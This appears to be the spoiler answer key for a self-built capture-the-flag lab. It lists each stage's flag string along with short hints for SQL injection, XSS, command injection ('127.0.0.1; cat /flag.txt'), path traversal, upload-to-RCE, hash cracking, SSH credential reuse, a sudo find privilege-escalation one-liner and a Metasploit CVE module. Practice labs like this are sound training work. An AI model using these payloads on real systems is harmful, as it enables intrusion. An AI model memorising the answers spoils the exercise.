# FLAGS — SPOILER ANSWER KEY (don't read until you're stuck)

| # | Stage | How it's meant to be found | Flag |
|---|-------|-----------------------------|------|
| 01 | OSINT 🟢 | view-source / curl `/team` (HTML comment) | `BLACKBOX{osint_starts_with_view_source}` |
| 02 | Recon 🟢 | Apache banner / index on legacy `:8081` | `BLACKBOX{recon_reads_the_banner}` |
| 03 | Enum 🟡 | `robots.txt` → `/backup/app.py.bak` | `BLACKBOX{b4ckup_f1les_are_recon_gold}` |
| 04 | Web SQLi 🟡 | UNION `SELECT ... FROM secret_flags` via `/search` or `/login` | `BLACKBOX{un10n_based_sql1_dump_complete}` |
| 05 | Web XSS(refl) 🟡 | `/search?q=<script>...` echoed raw — flag is the concept; award on working alert | `BLACKBOX{refl3cted_xss_pops}` * |
| 06 | Web XSS(stored) 🟡 | payload persisted via `/feedback` renders raw | `BLACKBOX{st0red_xss_persists}` * |
| 07 | IDOR 🟡 | logged-in `/profile?id=1` (admin's secret_note) | `BLACKBOX{id0r_let_me_read_your_profile}` |
| 08 | SSRF 🟡 | `/fetch?url=http://172.30.0.20/` (internal-only) | pull legacy banner / FLAG-02 via SSRF |
| 09 | Cmd-inj 🔴 | `/tools` (admin) `127.0.0.1; cat /flag.txt` or `/run?cmd=cat /flag.txt` | `BLACKBOX{c0mmand_1nject10n_is_a_free_shell}` |
| 10 | LFI 🔴 | `/page?file=../../../content/secret.txt` (or traverse further) | `BLACKBOX{lf1_reads_wh4t_it_should_not}` |
| 11 | Upload→RCE 🔴 | drop a script via `/upload`, exec via `/run?cmd=` → read `/srv/flag_upload.txt` | `BLACKBOX{unrestr1cted_upl0ad_equals_rce}` |
| 12 | Cred crack 🟡 | `john --format=raw-md5` the dumped hashes | award on first crack (e.g. `password123`) |
| 13 | Lateral 🔴 | SSH `jdoe:Winter2024!` → `~/user.txt` | `BLACKBOX{cr3dential_reuse_moves_you_sideways}` |
| 14 | Privesc 🔴 | `sudo find . -exec /bin/sh \; -quit` → `/root/root.txt` | `BLACKBOX{sud0_find_gtfobins_to_root}` |
| 15 | Loot 🔴 | root reads `/root/crown_jewels/FINAL_FLAG.txt` | `BLACKBOX{cr0wn_jewels_exfiltrated_game_over}` |
| — | CVE bonus 🔴 | Metasploit `apache_normalize_path_rce` or curl PoC on `:8081` | `BLACKBOX{cve_2021_41773_path_traversal}` |

\* FLAGS 05/06 are "prove-the-behavior" flags — there's no static string baked in; award yourself
when the payload actually fires. Add your own baked strings if you prefer verifiable flags (e.g. make
an "admin bot" that visits `/feedback` and posts a flag when your stored-XSS runs).

## Baked-in string locations (for editing/adding flags)
- FLAG-01: `web/templates/team.html`
- FLAG-02 + CVE bonus: `legacy/Dockerfile`
- FLAG-03: `web/app.py` (`/backup/app.py.bak`)
- FLAG-04: `db/init.sql` (`secret_flags`)
- FLAG-07: `db/init.sql` (admin `secret_note`)
- FLAG-09 / FLAG-11: `web/Dockerfile`
- FLAG-10: `web/content/secret.txt`
- FLAG-13/14/15: `internal/Dockerfile`
